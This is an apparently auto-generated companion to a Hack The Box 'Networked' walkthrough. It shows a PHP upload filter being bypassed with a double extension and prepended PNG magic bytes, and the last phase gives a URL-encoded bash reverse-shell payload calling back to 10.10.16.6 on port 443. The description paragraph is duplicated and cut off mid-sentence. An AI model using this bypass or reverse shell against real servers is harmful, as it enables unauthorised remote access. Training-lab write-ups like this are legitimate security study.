# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE46300CAD54678B`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Networked/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Networked/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon port scan 22/tcp ssh OpenSSH 7.4 (protocol 2.0) 80/tcp http Apache httpd 2.4.6 ((CentOS) PHP/5.4.16) web-content enumerate /backup and /uploads would be useful for us. /backup In this place, we can download the backup.tar But for /uploads we did not anything. When we upload a image from /upload.php, then we would see this image from /photos.php.So we guess we can upload the malicious image such as a web-shell I’ll jump over to the other page I have from the source, photos.php: The code only accepts image extensions, although it doesn’t check if it has any other extension before them. This can be exploited by adding “.php” before a valid extension, which can be exploitable, depending on the Apache configuration. Let’s try uploading a normal PHP shell with a PNG extension first. As expected, the image gets rejected due to invalid MIME type. The magic bytes for PNG are “89 50 4E 47

## Concept

1,Recon port scan 22/tcp ssh OpenSSH 7.4 (protocol 2.0) 80/tcp http Apache httpd 2.4.6 ((CentOS) PHP/5.4.16) web-content enumerate /backup and /uploads would be useful for us. /backup In this place, we can download the backup.tar But for /uploads we did not anything. When we upload a image from /upload.php, then we would see this image from /photos.php.So we guess we can upload the malicious image such as a web-shell I’ll jump over to the other page I have from the source, photos.php: The code only accepts image extensions, although it doesn’t check if it has any other extension before them. This can be exploited by adding “.php” before a valid extension, which can be exploitable, depending on the Apache configuration. Let’s try uploading a normal PHP shell with a PNG extension first. As expected, the image gets rejected due to invalid MIME type. The magic bytes for PNG are “89 50 4E 47

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
tar -xvf backup.tar

index.php
lib.php
photos.php
upload.php
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
upload.php

list ($foo,$ext) = getnameUpload($myFile["name"]);
    $validext = array('.jpg', '.png', '.gif', '.jpeg');
    $valid = false;
    foreach ($validext as $vext) {
      if (substr_compare($myFile["name"], $vext, -strlen($vext)) === 0) {
        $valid = true;
      }
    }

    if (!($valid)) {
      echo "Invalid image file";
      displayform();
      exit;
    }

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
shell.php.png

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
file shell.php.png

shell.php.png: PHP script, ASCII text
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
echo '89 50 4E 47 0D 0A 1A 0A' | xxd -p -r > mine_shell.php.png
cat shell.php.png >> mine_shell.php.png
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** payload:
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.16.6%2F443%200%3E%261%22

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Networked/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Networked/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
